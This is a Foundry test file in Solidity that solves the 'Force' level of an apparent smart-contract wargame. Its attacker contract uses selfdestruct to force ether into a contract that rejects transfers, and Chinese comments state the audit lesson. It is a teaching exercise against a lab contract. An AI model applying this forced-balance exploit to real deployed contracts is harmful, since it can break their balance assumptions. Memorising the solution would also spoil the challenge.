// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {ForceFactory} from "../src/levels/ForceFactory.sol";
import {Force} from "../src/levels/Force.sol";

// 自杀合约：把余额强行塞给目标（不触发目标任何代码）
contract ForceAttacker {
    constructor() payable {}

    function attack(address payable target) public {
        selfdestruct(target);
    }
}

// Level 7: Force
// 空合约拒绝一切转账，但 selfdestruct 强制转账绕过所有拒绝机制
// 审计教训：永远不能假设"合约余额为 0"
contract Level07_Force_Test is Test {
    address public player = makeAddr("player");
    ForceFactory public factory;
    Force public instance;

    function setUp() public {
        factory = new ForceFactory();
        instance = Force(factory.createInstance(player));
        assertEq(address(instance).balance, 0);
    }

    function test_Solve() public {
        // 部署自杀合约并带上 1 wei
        ForceAttacker attacker = new ForceAttacker{value: 1 wei}();

        // 自杀 → 余额强行转入 Force（receive/fallback 全部绕过）
        attacker.attack(payable(address(instance)));

        assertGt(address(instance).balance, 0, "balance should be forced in");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 7 not cleared"
        );
    }
}
